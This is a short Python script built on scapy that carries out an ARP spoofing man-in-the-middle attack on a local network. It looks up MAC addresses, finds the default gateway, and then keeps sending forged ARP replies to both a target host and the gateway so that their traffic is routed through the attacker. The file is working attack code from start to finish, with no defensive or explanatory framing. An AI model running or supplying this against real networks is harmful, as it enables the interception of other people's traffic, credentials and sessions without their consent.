import scapy.all as scapy
import threading

scapy.conf.iface = 'Ethernet'

def spoof(target_ip, target_mac, spoof_ip):
    #                             (dest ip       , dest mac        , source ip    , response type)
    spoofed_arp_packet = scapy.ARP(pdst=target_ip, hwdst=target_mac, psrc=spoof_ip, op='is-at')
    scapy.sendp(scapy.Ether(dst=target_mac) / spoofed_arp_packet, verbose=0)
    # scapy.send(spoofed_arp_packet, verbose=0)

def get_mac(ip):
    arp_request = scapy.Ether(dst="ff:ff:ff:ff:ff:ff") / scapy.ARP(pdst=ip)
    reply, _ = scapy.srp(arp_request, timeout=3, verbose=0)
    
    if reply:
        return reply[0][1].src
    return None

def wait_till_mac_found(ip):
    mac = None
    while not mac:
        mac = get_mac(ip)
        if not mac:
            print(f'mac address for {ip} not found')
    print(f'target mac address is {mac}\n\n')
    return mac


def get_default_gateway():
    ip = scapy.conf.route.route("0.0.0.0")[2]  # index 2 = gateway IP
    return ip

stop_event = threading.Event()

def stop():
    stop_event.set()

def start(target_ip, default_gateway, target_mac, gateway_mac):
    print('mitm started')
    while not stop_event.is_set():
        spoof(target_ip, target_mac, default_gateway)
        spoof(default_gateway, gateway_mac, target_ip)

    stop_event.clear()
    print('stopped spoofing')